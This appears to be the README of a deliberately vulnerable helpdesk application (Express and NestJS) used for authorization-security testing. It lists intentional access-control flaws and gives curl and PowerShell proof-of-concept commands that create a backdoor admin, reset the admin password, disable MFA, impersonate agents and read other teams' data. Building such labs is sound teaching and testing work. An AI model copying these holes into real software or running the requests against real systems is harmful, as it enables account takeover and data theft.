# Helpdesk Ticketing Platform

Internal support console where agents work tickets routed to their team, supervisors manage their team, and admins manage agents, teams, and SLA settings.

## Technology Stack

- Node.js 18+
- Express 4 (primary app) + EJS templates
- Sequelize 6 + SQLite
- JSON Web Tokens (httpOnly cookie) for authentication
- `express-jwt-permissions`, `express-oauth2-jwt-bearer` (authorization middleware surface)
- `multer` for ticket attachment uploads, `express-graphql` + `graphql` for the GraphQL entry point
- NestJS 10 companion (TypeScript, separate port) for guard-based authorization endpoints

## Setup

```bash
npm install
```

## Run

Express app:

```bash
npm start
```

NestJS companion (separate terminal):

```bash
npm run start:nest
```

Both at once:

```bash
npm run start:all
```

Application URLs:
- Express console: http://localhost:3000
- NestJS companion API: http://localhost:3001

The SQLite database is created and seeded automatically on Express startup.

## Seeded Accounts

- admin
  - email: `admin@helpdesk.local`
  - password: `Admin!234`
- supervisor (Billing Support)
  - email: `dmorgan@helpdesk.local`
  - password: `Super!234`
- supervisor (Technical Support)
  - email: `tgrant@helpdesk.local`
  - password: `Super!234`
- agent (Billing Support)
  - email: `ali@helpdesk.local`
  - password: `Agent!234`
- agent (Technical Support)
  - email: `bchen@helpdesk.local`
  - password: `Agent!234`

## Main Routes

Pages (Express):
- `/login`, `/dashboard`, `/tickets/:id`, `/profile`
- `/admin/agents`, `/admin/teams`, `/admin/settings`, `/admin/security-review`, `/reports`
- `/knowledge`, `/admin/attachments`

API (Express):
- `GET /api/tickets`, `GET /api/tickets/export.csv`, `GET /api/tickets/export/audit`
- `GET /api/tickets/:id`, `PATCH /api/tickets/:id`, `POST /api/tickets/:id/force-close`, `POST /api/tickets`
- `GET /api/tickets/:ticketId/comments`, `GET /api/tickets/:ticketId/comments/:commentId`, `POST /api/tickets/:ticketId/comments`
- `GET /api/agents`, `POST /api/agents`, `GET /api/agents/:id`, `POST /api/agents/:id/role`
- `GET /api/teams`, `DELETE /api/teams/:id`, `GET /api/teams/:teamId/tickets/:ticketId`
- `GET /api/reports/team-summary`, `GET /api/notifications`
- `GET /api/settings`, `PUT /api/settings/sla`
- `GET /api/profile`, `PATCH /api/profile`, `PATCH /api/profile/contact`
- `GET /api/admin/security-review`
- `POST /api/agents/:id/reset-password`, `POST /api/agents/:id/mfa`, `POST /api/agents/:id/api-token`, `POST /api/agents/:id/impersonate`
- `GET /api/attachments`, `GET /api/attachments/export`
- `POST /api/tickets/:ticketId/attachments`, `GET /api/tickets/:ticketId/attachments`, `GET /api/tickets/:ticketId/attachments/:attachmentId`, `GET /api/tickets/:ticketId/attachments/:attachmentId/download`
- `GET /api/articles`, `POST /api/articles/bulk-update`, `POST /api/articles/import`, `GET /api/articles/:id`, `PATCH /api/articles/:id`, `PATCH /api/articles/:id/content`, `POST /api/articles/:id/publish`
- `POST /api/articles/jobs/auto-approve`, `POST /api/webhooks/ticket-events`, `POST /graphql`

API (NestJS companion):
- `POST /nest/admin/agents/:id/suspend`
- `POST /nest/tickets/:id/escalate`
- `GET /nest/tickets/:id/audit`
- `GET /nest/teams/metrics`

Every route requires a valid authenticated session (JWT cookie for Express pages/API, JWT cookie or `Authorization: Bearer` for the NestJS companion).

## Authorization Patterns and Access

### 1) Function or Endpoint-Level (BFLA)

These privileged operations execute for any authenticated actor without checking role, permission, or scope:

- `POST /api/agents` — create an agent account (should require admin)
- `PUT /api/settings/sla` — change global SLA settings (should require admin)
- `DELETE /api/teams/:id` — delete a team (should require admin / `teams:manage`)
- `POST /api/tickets/:id/force-close` — force-close a ticket (should require `tickets:force-close`)
- `GET /api/tickets/export/audit` — export the ticket audit trail (should require `tickets:export`)
- `GET /api/admin/security-review` — staff/compliance snapshot (should require the admin role claim)
- `POST /nest/admin/agents/:id/suspend` — suspend an agent (should require admin)
- `POST /nest/tickets/:id/escalate` — escalate a ticket (should require supervisor/admin)
- `POST /api/agents/:id/reset-password` — reset another agent's password (should require admin)
- `POST /api/agents/:id/mfa` — disable/reset another agent's MFA (should require admin)
- `POST /api/agents/:id/api-token` — rotate/generate another agent's API token (should require admin)
- `POST /api/agents/:id/impersonate` — issue a session as another agent (should require admin)
- `POST /api/webhooks/ticket-events` — force-close/reassign/reopen a ticket via the internal webhook (should require supervisor/admin)
- `POST /api/articles/jobs/auto-approve` — batch-approve and publish pending articles (should require supervisor/admin)
- GraphQL `setAgentRole` mutation — change an agent's role with no role check (the REST equivalent `POST /api/agents/:id/role` **is** role-gated)

`POST /api/agents/:id/role` is the contrasting operation where the admin role **is** enforced.

### 2) Object or Record-Level (BOLA)

These endpoints return or aggregate records selected by server-side context (the actor's team) without applying that access boundary:

- `GET /api/tickets` — returns every team's tickets instead of the actor's team
- `GET /api/tickets/export.csv` — exports every team's tickets
- `GET /api/reports/team-summary` — returns volume for every team
- `GET /nest/teams/metrics` — returns metrics for every team
- `GET /nest/tickets/:id/audit` — returns any ticket's audit trail with no relationship/role policy
- `GET /api/attachments` — lists every team's stored attachments instead of the actor's team
- `GET /api/attachments/export` — bundles and returns every team's attachment file contents
- GraphQL `tickets` query — returns every team's tickets through the GraphQL entry point

`GET /api/notifications` is the contrasting endpoint, correctly scoped to the current agent. `GET /api/tickets/:ticketId/attachments` is the contrasting attachment list, scoped to the parent ticket's team.

### 3) Object Property or Field-Level (BOPLA)

These endpoints bind caller input to privileged fields or return privileged fields without filtering:

- `PATCH /api/profile` — mass-assigns `role` and `teamId` from the request body (self-service profile)
- `PATCH /api/tickets/:id` — mass-assigns `escalationLevel`, `assigneeId`, `slaPaused` (object is team-authorized first)
- `GET /api/agents/:id` — returns `performanceScore` and `internalNotes` to any agent
- `PATCH /api/articles/:id` — mass-assigns `ownerId`, `teamId`, `status` (publish), `approvalStatus` (approve) from the body (object is team-authorized first)
- `POST /api/articles/bulk-update` — applies caller-controlled `status`/`approvalStatus` to many articles at once
- `POST /api/articles/import` — maps imported rows straight to the model, letting the caller set `ownerId`, `teamId`, `status`, `approvalStatus`

`PATCH /api/profile/contact` is the contrasting endpoint, using an explicit field allowlist. `PATCH /api/articles/:id/content` (title/body allowlist) and `POST /api/articles/:id/publish` (role-gated approval) are the contrasting article operations.

### 4) Nested and Chained Resource Authorization

- `GET /api/tickets/:ticketId/comments/:commentId` — the parent ticket is authorized by team, but the comment is loaded by its own id with no internal-visibility check (failure mode 1: child unchecked)
- `GET /api/teams/:teamId/tickets/:ticketId` — team membership is authorized, but the ticket is loaded by its own id and is not bound to `teamId` (failure mode 2: parent-child binding not validated)
- `GET /api/tickets/:ticketId/attachments/:attachmentId/download` — the parent ticket is authorized by team, but the attachment is loaded by its own id with no binding to `ticketId`, so a file from another team's ticket is downloaded (failure mode 2, stored-resource flavour)

`GET /api/tickets/:ticketId/comments` (the list) is the contrasting path, filtering internal comments by role. `GET /api/tickets/:ticketId/attachments/:attachmentId` (metadata preview) is the contrasting attachment lookup, scoped to the parent ticket via `findOne({ where: { id, ticketId } })`.

## Verify Sinks

Tests confirm that an authenticated but under-privileged actor (a regular agent) can perform privileged operations, read other teams' records, set privileged fields, and reach nested child resources. Restart the application to reset data after state-changing tests (`npm start`).

Seeded data reference:

| Entity | ID | Owner / Team | Notes |
|--------|----|--------------|-------|
| Agent admin | 1 | — | role admin |
| Agent Alex Lin | 4 | Billing (team 1) | role agent |
| Agent Bee Chen | 5 | Technical (team 2) | role agent |
| Ticket "Duplicate invoice charge" | 1 | Billing (team 1) | has internal comment id 2 |
| Ticket "VPN drops every hour" | 3 | Technical (team 2) | other team |
| Comment (internal) | 2 | Ticket 1 / Billing | visibility internal |
| Team Billing | 1 | — | has tickets/agents |
| Team Technical | 2 | — | has tickets/agents |
| Team General Enquiries | 3 | — | empty (used by the delete-team test) |
| Attachment billing-invoice | 1 | Ticket 1 / Billing | text file |
| Attachment vpn-client-logs | 2 | Ticket 3 / Technical | other team's file |
| Article "Refund processing checklist" | 1 | Billing (team 1) | published / approved |
| Article "Invoice dispute macro" | 2 | Billing (team 1) | draft / pending |
| Article "VPN rekey troubleshooting runbook" | 3 | Technical (team 2) | other team, draft / pending |

### Authenticate

**Linux / macOS:**

```bash
curl -s -c cookies-agent.txt -d "email=ali@helpdesk.local&password=Agent!234" http://localhost:3000/login -o /dev/null
# Bearer token for the NestJS companion:
TOKEN=$(curl -s -D - -o /dev/null -d "email=ali@helpdesk.local&password=Agent!234" http://localhost:3000/login | grep -i set-cookie | sed 's/.*token=//;s/;.*//')
```

**Windows (PowerShell):**

```powershell
$agent = New-Object Microsoft.PowerShell.Commands.WebRequestSession
$login = Invoke-WebRequest -Uri "http://localhost:3000/login" -Method POST -Body @{email="ali@helpdesk.local"; password="Agent!234"} -WebSession $agent -UseBasicParsing -MaximumRedirection 0 -ErrorAction SilentlyContinue
$TOKEN = ($agent.Cookies.GetCookies("http://localhost:3000") | Where-Object { $_.Name -eq "token" }).Value
```

### 1) Function or Endpoint-Level (BFLA)

A regular agent performs every privileged operation. Covers all 8 BFLA sinks: (a) create agent, (b) update SLA, (c) delete team, (d) force-close, (e) audit export, (f) security review, (g) Nest suspend, (h) Nest escalate.

**Linux / macOS:**

```bash
# (a) create an admin account
curl -s -b cookies-agent.txt -H "Content-Type: application/json" -X POST \
  -d '{"name":"Backdoor","email":"backdoor@helpdesk.local","password":"x","role":"admin"}' \
  http://localhost:3000/api/agents
# (b) change global SLA settings
curl -s -b cookies-agent.txt -H "Content-Type: application/json" -X PUT \
  -d '{"firstResponseMinutes":5}' http://localhost:3000/api/settings/sla
# (c) delete a team (state-changing — restart afterward)
curl -s -b cookies-agent.txt -X DELETE http://localhost:3000/api/teams/3
# (d) force-close a ticket
curl -s -b cookies-agent.txt -X POST http://localhost:3000/api/tickets/1/force-close
# (e) export the full ticket audit trail
curl -s -b cookies-agent.txt http://localhost:3000/api/tickets/export/audit
# (f) read the staff/compliance snapshot
curl -s -b cookies-agent.txt http://localhost:3000/api/admin/security-review
# (g) suspend an agent (NestJS)
curl -s -H "Authorization: Bearer $TOKEN" -X POST http://localhost:3001/nest/admin/agents/1/suspend
# (h) escalate a ticket (NestJS)
curl -s -H "Authorization: Bearer $TOKEN" -X POST http://localhost:3001/nest/tickets/1/escalate
```

**Windows (PowerShell):**

```powershell
Invoke-WebRequest -Uri "http://localhost:3000/api/agents" -Method POST -WebSession $agent -ContentType "application/json" -Body '{"name":"Backdoor","email":"backdoor@helpdesk.local","password":"x","role":"admin"}' -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/settings/sla" -Method PUT -WebSession $agent -ContentType "application/json" -Body '{"firstResponseMinutes":5}' -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/teams/3" -Method DELETE -WebSession $agent -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/tickets/1/force-close" -Method POST -WebSession $agent -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/tickets/export/audit" -WebSession $agent -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/admin/security-review" -WebSession $agent -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3001/nest/admin/agents/1/suspend" -Method POST -Headers @{Authorization="Bearer $TOKEN"} -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3001/nest/tickets/1/escalate" -Method POST -Headers @{Authorization="Bearer $TOKEN"} -UseBasicParsing
```

**Expected:** Each request returns `200`/`201` and performs the privileged action (admin account created, SLA changed, team deleted, ticket force-closed, audit exported, snapshot returned, agent suspended, ticket escalated) even though the caller is a regular agent. Restart the app after the state-changing calls.

### 2) Object or Record-Level (BOLA)

A Billing-team agent reads Technical-team records. Covers all 5 BOLA sinks: (a) ticket queue, (b) CSV export, (c) team report, (d) Nest team metrics, (e) Nest ticket audit (ticket 3 belongs to the Technical team).

**Linux / macOS:**

```bash
# (a) ticket queue — every team's tickets
curl -s -b cookies-agent.txt http://localhost:3000/api/tickets
# (b) CSV export — every team's tickets
curl -s -b cookies-agent.txt http://localhost:3000/api/tickets/export.csv
# (c) team summary — every team
curl -s -b cookies-agent.txt http://localhost:3000/api/reports/team-summary
# (d) Nest team metrics — every team
curl -s -H "Authorization: Bearer $TOKEN" http://localhost:3001/nest/teams/metrics
# (e) Nest audit trail for another team's ticket
curl -s -H "Authorization: Bearer $TOKEN" http://localhost:3001/nest/tickets/3/audit
```

**Windows (PowerShell):**

```powershell
Invoke-WebRequest -Uri "http://localhost:3000/api/tickets" -WebSession $agent -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/tickets/export.csv" -WebSession $agent -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/reports/team-summary" -WebSession $agent -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3001/nest/teams/metrics" -Headers @{Authorization="Bearer $TOKEN"} -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3001/nest/tickets/3/audit" -Headers @{Authorization="Bearer $TOKEN"} -UseBasicParsing
```

**Expected:** The queue/CSV/report/metrics responses include `teamId` 1 **and** 2, and the audit call returns ticket 3's trail (Technical team) — all exposing the Technical team's records to a Billing agent.

Through the frontend: open http://localhost:3000/dashboard as the agent — the "Open work" table already lists tickets from both teams, and the **Reports** page renders every team's volume.

### 3) Object Property or Field-Level (BOPLA)

A regular agent escalates their own account to admin, sets a supervisor-only ticket field, and reads internal HR fields.

**Linux / macOS:**

```bash
curl -s -b cookies-agent.txt -H "Content-Type: application/json" -X PATCH \
  -d '{"role":"admin"}' http://localhost:3000/api/profile
curl -s -b cookies-agent.txt -H "Content-Type: application/json" -X PATCH \
  -d '{"escalationLevel":9,"slaPaused":true}' http://localhost:3000/api/tickets/1
curl -s -b cookies-agent.txt http://localhost:3000/api/agents/1
```

**Windows (PowerShell):**

```powershell
Invoke-WebRequest -Uri "http://localhost:3000/api/profile" -Method PATCH -WebSession $agent -ContentType "application/json" -Body '{"role":"admin"}' -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/tickets/1" -Method PATCH -WebSession $agent -ContentType "application/json" -Body '{"escalationLevel":9,"slaPaused":true}' -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/agents/1" -WebSession $agent -UseBasicParsing
```

**Expected:** The profile response shows `"role":"admin"`; the ticket response shows `escalationLevel: 9`; the agent response includes `performanceScore` and `internalNotes`. Restart the app afterward to reset.

### 4) Nested and Chained Resource Authorization

**Linux / macOS:**

```bash
# Failure mode 1 — internal comment leaked through by-id lookup
curl -s -b cookies-agent.txt http://localhost:3000/api/tickets/1/comments/2
# Failure mode 2 — team-1 agent reads a team-2 ticket through the team-scoped route
curl -s -b cookies-agent.txt http://localhost:3000/api/teams/1/tickets/3
```

**Windows (PowerShell):**

```powershell
Invoke-WebRequest -Uri "http://localhost:3000/api/tickets/1/comments/2" -WebSession $agent -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/teams/1/tickets/3" -WebSession $agent -UseBasicParsing
```

**Expected:** The first request returns the `internal` comment to a regular agent; the second returns ticket 3 (Technical team) to a Billing-team agent who supplied their own `teamId`.

**Through the frontend:** sign in as the agent (`ali@helpdesk.local`) and stay on the **Dashboard**. The **Notifications** feed is built server-side and contains two items the application links for you — you do not type any id or change any field; you only click the link the app generated:

- *Failure mode 2 (cross-team ticket):* the notification "Ticket #3 flagged as a possible duplicate of your #1" shows a **View ticket** link. The app builds it as `/api/teams/<your-own-team>/tickets/3` using your authenticated team (1) — the ticket number comes from the notification, not from you. Clicking it shows ticket 3 (Technical team) in the result line, even though you belong to team 1 only.
- *Failure mode 1 (internal comment):* the notification "You were mentioned in an internal note on ticket #1" shows a **View note** link to comment 2. The ticket-1 comment list hides internal notes from agents, but clicking the app-generated link reveals the internal note (`[internal] Possible billing-engine retry bug…`).

In the safe version the same two links return "Ticket not available (404)" and "Note not available (403)" — the team-scoped lookup no longer crosses teams and the internal note requires supervisor/admin.

### 5) Security-sensitive Function-Level (BFLA) — credentials

A regular agent resets another agent's password, disables their MFA, rotates their API token, and starts an impersonation session — all admin-only operations.

**Linux / macOS:**

```bash
curl -s -b cookies-agent.txt -H "Content-Type: application/json" -X POST \
  -d '{"password":"Pwned!234"}' http://localhost:3000/api/agents/1/reset-password
curl -s -b cookies-agent.txt -X POST http://localhost:3000/api/agents/1/mfa
curl -s -b cookies-agent.txt -X POST http://localhost:3000/api/agents/1/api-token
curl -s -b cookies-agent.txt -X POST http://localhost:3000/api/agents/5/impersonate
```

**Windows (PowerShell):**

```powershell
Invoke-WebRequest -Uri "http://localhost:3000/api/agents/1/reset-password" -Method POST -WebSession $agent -ContentType "application/json" -Body '{"password":"Pwned!234"}' -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/agents/1/mfa" -Method POST -WebSession $agent -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/agents/1/api-token" -Method POST -WebSession $agent -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/agents/5/impersonate" -Method POST -WebSession $agent -UseBasicParsing
```

**Expected:** Each returns `200` — the admin password is reset to a known value, MFA is turned off, a new API token is issued, and an impersonation cookie for another agent is set, all from a regular agent session. Restart the app afterward. Through the frontend, the **Agents** page "Credentials & security" card runs the same four actions.

### 6) Object or Record-Level (BOLA) — stored files

A Billing-team agent lists and exports every team's attachments, including the Technical team's file contents.

**Linux / macOS:**

```bash
curl -s -b cookies-agent.txt http://localhost:3000/api/attachments
curl -s -b cookies-agent.txt http://localhost:3000/api/attachments/export
```

**Windows (PowerShell):**

```powershell
Invoke-WebRequest -Uri "http://localhost:3000/api/attachments" -WebSession $agent -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/attachments/export" -WebSession $agent -UseBasicParsing
```

**Expected:** Both responses include attachment `id` 1 (Billing) **and** 2 (Technical); the export response includes the full text of the Technical team's `vpn-client-logs-3380.txt`. Through the frontend, the **Attachments** page "All attachments" table lists files from both teams.

### 7) Object Property or Field-Level (BOPLA) — knowledge base

A regular agent publishes and approves a draft article, transfers its ownership and tenant, and mass-assigns the same privileged fields through the bulk-update and import vectors.

**Linux / macOS:**

```bash
# mass-assign owner, tenant, status, approval on a single article
curl -s -b cookies-agent.txt -H "Content-Type: application/json" -X PATCH \
  -d '{"approvalStatus":"approved","status":"published","ownerId":5,"teamId":2}' http://localhost:3000/api/articles/2
# bulk-update privileged fields across articles
curl -s -b cookies-agent.txt -H "Content-Type: application/json" -X POST \
  -d '{"ids":[1,2],"fields":{"approvalStatus":"approved","status":"published"}}' http://localhost:3000/api/articles/bulk-update
# import rows that set owner, tenant, approval directly
curl -s -b cookies-agent.txt -H "Content-Type: application/json" -X POST \
  -d '{"articles":[{"title":"Injected","body":"x","ownerId":5,"teamId":2,"status":"published","approvalStatus":"approved"}]}' http://localhost:3000/api/articles/import
```

**Windows (PowerShell):**

```powershell
Invoke-WebRequest -Uri "http://localhost:3000/api/articles/2" -Method PATCH -WebSession $agent -ContentType "application/json" -Body '{"approvalStatus":"approved","status":"published","ownerId":5,"teamId":2}' -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/articles/bulk-update" -Method POST -WebSession $agent -ContentType "application/json" -Body '{"ids":[1,2],"fields":{"approvalStatus":"approved","status":"published"}}' -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/articles/import" -Method POST -WebSession $agent -ContentType "application/json" -Body '{"articles":[{"title":"Injected","body":"x","ownerId":5,"teamId":2,"status":"published","approvalStatus":"approved"}]}' -UseBasicParsing
```

**Expected:** The PATCH response shows `status: "published"`, `approvalStatus: "approved"`, `ownerId: 5`, `teamId: 2`; bulk-update returns the updated ids; import creates an article with the caller-supplied privileged fields. Restart the app afterward. Through the frontend, the **Knowledge** page editor, bulk-update, and import forms perform the same writes.

### 8) Nested stored-resource (failure mode 2) — file download

A Billing-team agent combines their own authorized ticket (`1`) with an attachment id (`2`) that belongs to the Technical team's ticket. The parent ticket is authorized but the attachment is fetched by its own id and is not bound to the ticket.

**Linux / macOS:**

```bash
curl -s -b cookies-agent.txt http://localhost:3000/api/tickets/1/attachments/2/download
```

**Windows (PowerShell):**

```powershell
Invoke-WebRequest -Uri "http://localhost:3000/api/tickets/1/attachments/2/download" -WebSession $agent -UseBasicParsing
```

**Expected:** The Technical team's `vpn-client-logs-3380.txt` is downloaded even though the agent only belongs to Billing. The contrasting metadata route `GET /api/tickets/1/attachments/2` returns `404`, because it scopes the lookup to the parent ticket. Through the frontend, the **Attachments** page "Open stored file" form (ticket `1`, attachment `2`) shows the cross-team file content.

### 9) Alternate entry points (GraphQL, webhook, worker)

The same privileged operations are exposed through GraphQL, the internal webhook, and the batch worker with no role check, even though their REST equivalents are role-gated.

**Linux / macOS:**

```bash
# GraphQL: change an agent's role (REST /role is admin-only)
curl -s -b cookies-agent.txt -H "Content-Type: application/json" -X POST \
  -d '{"query":"mutation{ setAgentRole(id:4, role:\"admin\"){ id role } }"}' http://localhost:3000/graphql
# GraphQL: read every team's tickets
curl -s -b cookies-agent.txt -H "Content-Type: application/json" -X POST \
  -d '{"query":"{ tickets { id teamId } }"}' http://localhost:3000/graphql
# Webhook: force-close another team's ticket
curl -s -b cookies-agent.txt -H "Content-Type: application/json" -X POST \
  -d '{"ticketId":3,"action":"force-close"}' http://localhost:3000/api/webhooks/ticket-events
# Worker: auto-approve and publish all pending articles
curl -s -b cookies-agent.txt -X POST http://localhost:3000/api/articles/jobs/auto-approve
```

**Windows (PowerShell):**

```powershell
Invoke-WebRequest -Uri "http://localhost:3000/graphql" -Method POST -WebSession $agent -ContentType "application/json" -Body '{"query":"mutation{ setAgentRole(id:4, role:\"admin\"){ id role } }"}' -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/graphql" -Method POST -WebSession $agent -ContentType "application/json" -Body '{"query":"{ tickets { id teamId } }"}' -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/webhooks/ticket-events" -Method POST -WebSession $agent -ContentType "application/json" -Body '{"ticketId":3,"action":"force-close"}' -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/articles/jobs/auto-approve" -Method POST -WebSession $agent -UseBasicParsing
```

**Expected:** `setAgentRole` returns the agent with `role: "admin"`; `tickets` returns teams 1 and 2; the webhook closes Technical-team ticket 3; the worker approves and publishes every pending article. Restart the app afterward.

## Role Flows

- agent: view team dashboard, open tickets, add comments, edit own profile contact details, upload ticket attachments, edit own-team knowledge articles
- supervisor: agent flows plus team reports, escalations, and article publishing/approval
- admin: manage agents and teams, edit SLA settings, review staff posture, reset credentials and MFA, rotate tokens, impersonate

## Deferred Escalation via Background Worker (asynchronous BFLA)

Escalating a ticket is a privileged operation that requires the `tickets:escalate` permission (supervisor or admin). It is exposed through two paths that share one rule, `canEscalate(actor)`:

- **Synchronous, correctly gated:** `POST /api/ticket-escalations/:id/escalate` calls `canEscalate(req.user)` and returns `403` for an agent.
- **Deferred, vulnerable:** `POST /api/ticket-escalations/:id/schedule` only verifies the caller can view the ticket (same team, or admin), then enqueues a job. A background worker (`setInterval`) drains the queue and escalates the ticket under the application's own service identity (`service-worker`). The worker **executes under the service identity without evaluating the originating actor's authorization** — it never calls `canEscalate` for the agent that scheduled the job. The permission enforced on the synchronous path is bypassed on the deferred path.

Authentication is always required (CWE-862, not CWE-306), and the agent schedules escalation of a ticket on their own team that they may already view (not IDOR/CWE-639). The missing control is the function-level permission check on the deferred execution path.

| Category | Operation | Source | Sink | Vulnerable here | File:line |
|---|---|---|---|---|---|
| BFLA (deferred / worker, service identity) | Escalate ticket | `POST /api/ticket-escalations/:id/schedule` handler (`routes/ticketJobs.js:14`, binds `req.params.id` / `req.user`), which hands the job to the worker via `enqueue(...)` at `routes/ticketJobs.js:20`; drained by the worker at `services/deferredQueue.js:33` | `ticket.save()` + `AuditEntry.create(...)` in `escalateTicket(...)` (`services/deferredQueue.js:19`) | the worker runs `escalateTicket` under `service-worker` and never calls `canEscalate` for the scheduling actor | sink `services/deferredQueue.js:19` |

Contrast (gated, same rule): synchronous `POST /api/ticket-escalations/:id/escalate` — `routes/ticketJobs.js:9` (`canEscalate(req.user)`).

### Verify

Ticket 1 belongs to the Billing team. Alex Lin (`ali@helpdesk.local` / `Agent!234`) is a billing **agent** (no `tickets:escalate`); Dana Morgan (`dmorgan@helpdesk.local` / `Super!234`) is the billing **supervisor**.

**Linux / macOS:**

```bash
B=http://localhost:3000
curl -s -c alex.txt -d "email=ali@helpdesk.local&password=Agent!234" $B/login -o /dev/null
# Synchronous gated path: agent denied
curl -s -o /dev/null -w "%{http_code}\n" -b alex.txt -X POST $B/api/ticket-escalations/1/escalate     # 403
# Deferred path: agent schedules the same privileged escalation
curl -s -o /dev/null -w "%{http_code}\n" -b alex.txt -X POST $B/api/ticket-escalations/1/schedule      # 202
sleep 2
curl -s -b alex.txt $B/api/tickets/1     # "status":"escalated", escalationLevel incremented
```

**Windows (PowerShell):**

```powershell
$alex = New-Object Microsoft.PowerShell.Commands.WebRequestSession
Invoke-WebRequest -Uri "http://localhost:3000/login" -Method POST -Body @{email="ali@helpdesk.local"; password="Agent!234"} -WebSession $alex -UseBasicParsing | Out-Null
function code($u){ try { (Invoke-WebRequest -Uri "http://localhost:3000$u" -Method POST -WebSession $alex -UseBasicParsing).StatusCode } catch { $_.Exception.Response.StatusCode.value__ } }
code "/api/ticket-escalations/1/escalate"   # 403
code "/api/ticket-escalations/1/schedule"   # 202
Start-Sleep -Seconds 2
(Invoke-WebRequest -Uri "http://localhost:3000/api/tickets/1" -WebSession $alex -UseBasicParsing).Content   # status escalated
```

**Expected:** the synchronous path returns `403` for the agent; the deferred path returns `202` and the worker escalates the ticket (status `escalated`, `escalationLevel` incremented) under `service-worker`, an action the agent could not perform directly. In the safe project the worker records an `escalation-denied` audit entry and leaves the ticket unchanged.
